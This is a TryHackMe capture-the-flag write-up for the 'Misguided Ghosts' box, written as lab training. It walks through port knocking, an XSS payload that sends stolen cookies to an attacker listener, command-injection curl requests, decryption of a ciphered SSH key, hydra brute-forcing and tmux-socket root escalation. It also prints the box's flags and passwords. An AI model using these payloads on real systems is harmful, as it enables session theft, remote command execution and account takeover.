---
tags:
  - CTF
  - TryHackMe
  - writeup
  - port-knocking
  - pcap-analysis
  - xss
  - cookie-stealing
  - command-injection
  - docker-escape
  - vigenere-cipher
  - ssh-key-decryption
  - smb-enumeration
  - tmux-socket
  - pivoting
difficulty: Hard
platform: TryHackMe
date: 2026-04-02
status: Pwned ✅
flags:
  user: "{d0ck3r_35c4p3}"
  root: "{p1v0t1ng_15_fun}"
---

# Misguided Ghosts — TryHackMe

## Summary

Misguided Ghosts is a Paramore-themed hard box requiring a multi-stage attack chain. Initial access begins with anonymous FTP containing a PCAP file with a port-knocking sequence. After knocking open port 8080, a Flask web app is exploited via XSS cookie stealing to gain admin access, revealing a command injection vulnerability that provides a root shell inside a Docker container. A Vigenere-ciphered RSA private key is recovered from the container, decrypted with the key `butterfly` (a Paramore song), and used to SSH to the host as `zac`. Lateral movement to `hayley` is achieved by brute-forcing SSH with passwords found in a local SMB share. Root is obtained by attaching to a tmux session running as root via a Unix socket accessible to the `paramore` group.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `{d0ck3r_35c4p3}` |
| Root flag | `{p1v0t1ng_15_fun}` |

---

## Enumeration

```
<IP>    misguided_ghosts.thm
```

```bash
nmap -sC -sV -p- <IP>
# Port 21 - FTP (anonymous login allowed)
# Port 22 - SSH
# Port 8080 - FILTERED (hidden behind port knock)
```

Anonymous FTP access to a `pub` directory reveals three files: `info.txt` (signed by "Paramore"), `jokes.txt` (knock-knock jokes hinting at port knocking), and `trace.pcapng` (network capture with the knock sequence).

---

## Step 1 — PCAP Analysis: Extracting the Port Knock Sequence

The PCAP file contains SYN packets from .128 to .131 that are all RST'd, indicating a port-knocking sequence.

```bash
tshark -r trace.pcapng -Y "tcp.flags.syn==1 && tcp.flags.ack==0" \
  -T fields -e frame.number -e ip.src -e ip.dst -e tcp.dstport
# Frame 5:  port 7864
# Frame 11: port 8273
# Frame 17: port 9241
# Frame 56: port 12007
# Frame 871: port 60753
```

> [!tip] **PCAP SYN-Only Filtering for Port Knocking**
> When analyzing PCAPs for port knock sequences, filter for SYN packets without the ACK flag set. The destination ports in frame order reveal the knock sequence.

---

## Step 2 — Port Knocking to Open Port 8080

```bash
knock <IP> 7864 8273 9241 12007 60753
# All 5 ports required in exact order
# Port 8080 now shows as OPEN
```

```bash
nmap -p 8080 <IP> --open
# 8080/tcp open http-proxy
```

> [!warning] **All Knock Ports Required**
> Subsets of the sequence or reversed order will change port state from filtered to closed but will not open the service. The complete 5-port sequence in exact order is required.

---

## Step 3 — Web Application Enumeration (Port 8080 HTTPS)

The Flask app uses Materialize CSS with a Paramore theme (Hayley Williams image). Key endpoints discovered:

```bash
ffuf -u https://<IP>:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt -k
# /login    (200) - Login form
# /console  (200) - Werkzeug debugger (PIN-protected)
# /dashboard (302) - Redirects to login
```

Default credentials `zac:zac` work for login. Cookie format is simple: `login=zac_from_paramore`.

---

## Step 4 — XSS Cookie Stealing for Admin Access

The dashboard has a post form (title/subtitle) with a note that "admins will check every two minutes." SSTI was tested and rendered literally, but XSS works.

```bash
# Start listener
nc -lvnp 9999
```

Post an XSS payload as the title:

```html
<script>new Image().src="http://<YOUR_IP>:9999/?c="+document.cookie</script>
```

```bash
# Captured admin cookie:
# login=hayley_is_admin
```

> [!tip] **XSS Over SSTI**
> When template injection renders literally but the app mentions admin review, XSS cookie stealing is the intended vector. The admin bot (Puppeteer) visits posted content on a schedule.

---

## Step 5 — Admin Enumeration and Command Injection

Using the admin cookie, ffuf reveals an admin-only endpoint:

```bash
ffuf -u https://<IP>:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt \
  -k -b "login=hayley_is_admin" -fc 302
# /photos (200) - File "upload" form using GET method
```

The `image` parameter is vulnerable to command injection:

```bash
curl -sk "https://<IP>:8080/photos?image=;id" -b "login=hayley_is_admin"
# uid=0(root) gid=0(root) - Running as root in Alpine Docker container
```

> [!important] **Space Character Handling in Command Injection**
> The `$IFS` variable works as a space substitute. Both `+` and `%20` fail in this context. When using curl from your local machine, escape `$IFS` as `\$IFS` to prevent local shell interpolation.

---

## Step 6 — Docker Container Enumeration

```bash
# Confirm container
curl -sk "https://<IP>:8080/photos?image=;ls\$IFS/.dockerenv" -b "login=hayley_is_admin"
# .dockerenv exists - confirmed Docker container

# Find SSH key
curl -sk "https://<IP>:8080/photos?image=;ls\$IFS-la\$IFS/home/zac/notes/" \
  -b "login=hayley_is_admin"
# .id_rsa   - RSA private key (ciphered)
# .secret   - Note about the cipher
```

The `.secret` file reveals: the key is ciphered and "Zac knows how to get the key to the cipher."

---

## Step 7 — Vigenere Cipher Decryption of RSA Key

The RSA key body starts with `NCB` instead of the expected `MII`. The shifts are inconsistent (M→N is +1, I→C is -6, I→B is -7), confirming a Vigenere cipher rather than a simple rotation.

```bash
# Extract the full ciphered key
curl -sk "https://<IP>:8080/photos?image=;cat\$IFS/home/zac/notes/.id_rsa" \
  -b "login=hayley_is_admin" | grep '<pre>' -A100
```

The Vigenere key is `butterfly` (a Paramore song from the *Brand New Eyes* album). Decrypt in CyberChef using Vigenere Decode with key `butterfly`.

```bash
# Rebuild the PEM file with decrypted body
cat > zac_key << 'EOF'
-----BEGIN RSA PRIVATE KEY-----
<decrypted base64 body>
-----END RSA PRIVATE KEY-----
EOF
chmod 600 zac_key

# Validate
ssh-keygen -y -f zac_key
# Should print public key if format is valid
```

> [!note] **PEM Header as Known Plaintext**
> Every RSA private key's base64 body begins with `MII`. Comparing this known plaintext against the ciphertext reveals the cipher type. Inconsistent character shifts rule out ROT/Caesar and point to polyalphabetic ciphers like Vigenere.

---

## Step 8 — SSH to Host as Zac

```bash
ssh -i zac_key zac@<IP>
```

---

## Step 9 — Lateral Movement: Zac → Hayley

Internal SMB is running on localhost:445 only. The SMB config reveals a `[local]` share at `/var/smb` described as "Local list of passwords for our services."

```bash
cat /var/smb/passwords.bak
# 20 passwords listed
```

Brute-force SSH with the password list:

```bash
hydra -l hayley -P passwords.txt ssh://<IP>
# [22][ssh] login: hayley  password: aBc123!
```

```bash
su - hayley
# Password: aBc123!
cat ~/user.txt
# {d0ck3r_35c4p3}
```

---

## Step 10 — Privilege Escalation: Tmux Socket as Root

Hayley is in the `paramore` group. A Unix socket at `/opt/.details` is owned by `root:paramore`.

```bash
ls -la /opt/.details
# srw-rw---- 1 root paramore 0 ... /opt/.details
```

Process enumeration reveals this is a tmux socket:

```bash
ps -auwx | grep tmux
# root ... /usr/bin/tmux -S /opt/.details new -s vpn -d
```

Attach to the root tmux session:

```bash
tmux -S /opt/.details attach -t vpn
```

```bash
cat /root/root.txt
# {p1v0t1ng_15_fun}
```

> [!important] **Tmux Sockets as Privesc Vectors**
> When a tmux session runs as root with a socket file accessible by a non-root group, any member of that group can attach to it and inherit the root shell. Always check process listings for tmux/screen sessions and verify socket permissions.

---

## Attack Chain Summary

```
Port 21 FTP anonymous → info.txt, jokes.txt, trace.pcapng
  → PCAP analysis → port knock sequence (7864, 8273, 9241, 12007, 60753)
    → Port 8080 HTTPS opens → Flask app
      → Login as zac:zac → dashboard
        → XSS cookie steal → hayley_is_admin cookie
          → /photos endpoint → command injection as root (Docker)
            → /home/zac/notes/.id_rsa (Vigenere ciphered)
              → Decrypt with key "butterfly" → valid RSA key
                → SSH as zac to host
                  → /var/smb/passwords.bak → 20 passwords
                    → Hydra SSH brute-force → hayley:aBc123!
                      → user flag: {d0ck3r_35c4p3}
                        → paramore group → /opt/.details tmux socket
                          → tmux attach as root → root flag: {p1v0t1ng_15_fun}
```

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Werkzeug `/console` | PIN-protected, unnecessary with command injection available |
| SSTI on dashboard posts | Rendered literally, not processed as template code |
| `sudo visudo` as hayley | Kills SSH session (trap), tmux socket is the intended root path |
| SMB passwords for `su` | Passwords are SMB-specific, only one (`aBc123!`) works for SSH |
| Wix blog site (`bobloblaw321.wixsite.com`) | Room creator's CTF blog, flavor/context only |
| `www.jake-ruston.com` from PCAP | Another context site, no cipher key hints |

---

## Bad Habits This Room Catches

> [!danger] **`ps auwx` — Check Running Processes for Every User**
> This is how you find the root tmux session (`/usr/bin/tmux -S /opt/.details new -s vpn -d`) that is the intended privesc vector. Most beginners run `sudo -l`, check SUID binaries, and stop there. Process listings reveal services, cron-spawned scripts, and interactive sessions running as other users that no other enumeration tool will show. If you skip `ps auwx`, you miss the entire root path on this box.

> [!danger] **`ss -tlnp` — Enumerate Localhost-Only Services**
> The SMB share on `localhost:445` is invisible from your attacker machine's nmap scan. Running `ss -tlnp` (or `netstat -tulnp`) after landing on the host reveals the internal SMB service, which contains the password list that enables lateral movement from `zac` to `hayley`. Internal services are pivoting gold — they exist specifically because they weren't meant to be exposed, which often means weaker security.

> [!danger] **`ls -la /opt/` and `/opt/.*` — Check for Non-Standard Hidden Files at Common Paths**
> The tmux socket at `/opt/.details` is a hidden file in a directory you'd normally associate with optional software packages. Beginners scan `/tmp`, `/home`, and `/var` but skip hidden files in `/opt`, `/srv`, and `/usr/local`. A quick `find / -name ".*" -type s 2>/dev/null` catches Unix sockets like this one. Socket files are almost always interesting.

---

## Don't Walk Into This

> [!warning] **`sudo visudo` Without Checking What It Actually Does**
> As `hayley`, running `sudo visudo` (or similar sudo commands that seem like escalation opportunities) kills your SSH session — it's a trap planted by the room. The instinct is "I have sudo on something, let me try it immediately." The correct approach is to enumerate *all* options first (`sudo -l`, process listings, group memberships) before committing to an action that might burn your shell. Always have a backup session or tmux/screen running before testing sudo escalation paths.

> [!warning] **Using `$IFS` in Curl Without Escaping**
> When exploiting command injection via curl from your local machine, writing `$IFS` without escaping it as `\$IFS` causes your *local* shell to expand the variable (to a space) before curl sends the request. The result is a silently malformed URL that returns no output or generic errors. The instinct is to copy-paste the payload directly, but shell metacharacters in curl arguments need escaping. Always test with `echo` first to see what your shell actually sends.

> [!warning] **Chasing the Werkzeug Console When You Already Have Command Injection**
> Port 8080's `/console` endpoint is a Werkzeug debugger that's PIN-protected. The instinct is to spend time cracking the PIN, but you already have unauthenticated command injection via `/photos`. Don't tunnel-vision on a harder path when an easier one is already open. Check your existing capabilities before investing time in a new attack vector.

---

## Key Concepts

**Port Knocking**
Port knocking is a stealth technique where a service port remains filtered/closed until a specific sequence of connection attempts is made to predetermined ports. The knock sequence is often hidden in network captures or hinted at through contextual clues. The daemon monitors for the correct sequence and dynamically opens firewall rules. All ports must be hit in exact order, and the sequence typically has a timeout window.

**Vigenere Cipher on Binary Data**
The Vigenere cipher applies a repeating keyword to shift characters in the plaintext. When applied to base64-encoded data (like PEM keys), the cipher operates on the base64 character set. Known plaintext attacks are effective: since RSA PEM bodies always start with `MII`, comparing against ciphertext characters reveals the key. Inconsistent shifts between corresponding characters distinguish Vigenere from simple substitution ciphers.

**Docker Container Escape via Credential Recovery**
When command execution is achieved inside a Docker container, the container's filesystem may contain credentials or keys for the host system. Rather than exploiting Docker itself, recovering SSH keys, passwords, or configuration files from mounted volumes or application data provides a path to the host. This is a common CTF pattern where the container is a stepping stone, not the final target.

**XSS Cookie Stealing with Admin Bot**
When an application stores posted content and mentions admin review, a stored XSS attack can capture admin session cookies. The admin bot (often Puppeteer or Selenium) visits the page on a schedule, executing the injected JavaScript. Simple cookie formats without HttpOnly flags are directly exfiltrable via image requests to an attacker-controlled listener.

**Tmux Socket Privilege Escalation**
Tmux can use Unix sockets instead of the default server socket. When a tmux session runs as root with a custom socket path (`-S /path`), and the socket file's group permissions allow access by non-root users, those users can attach to the session and inherit the root context. This is functionally equivalent to having root shell access and is identified by checking running processes for tmux/screen with custom socket paths.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning and service enumeration |
| `ftp` | Anonymous FTP access to retrieve files |
| `tshark` | PCAP analysis to extract port knock sequence |
| `knock` | Port knocking to open filtered services |
| `ffuf` | Web directory and endpoint fuzzing |
| `curl` | HTTP requests, command injection exploitation |
| `nc` | Netcat listener for XSS cookie capture |
| `CyberChef` | Vigenere cipher decryption of RSA key |
| `hydra` | SSH brute-force with password list |
| `ssh` | Remote access with key and password authentication |
| `tmux` | Attaching to root tmux session via socket |

---

## Lessons Learned

1. **PCAP files often contain operational intelligence, not just credentials.** In this case the PCAP revealed a port-knocking sequence rather than cleartext passwords. Always analyze all traffic patterns including SYN-only packets and DNS queries.

2. **Thematic consistency in CTFs is a solving tool.** The Paramore theme ran through every stage: character names as usernames, song titles as cipher keys, band-related group names for permissions. Recognizing the theme narrows the search space for passwords and keys dramatically.

3. **Shell variable interpolation can sabotage remote exploitation.** Using `$IFS` in curl commands from a local shell requires escaping (`\$IFS`) to prevent the local shell from expanding it before transmission. This is a common gotcha that produces silent failures.

4. **Internal-only services are pivoting targets, not dead ends.** The localhost-only SMB share wasn't directly accessible but contained a password list that enabled lateral movement. Always enumerate internal listeners with `ss -tunlp` after gaining host access.

5. **Process listings reveal hidden privesc vectors.** The tmux root session wasn't discoverable through `sudo -l`, SUID binaries, or cron jobs. A simple `ps -auwx` revealed the running tmux process with its socket path, which was the actual intended root vector.

*TryHackMe — Misguided Ghosts | Pwned*
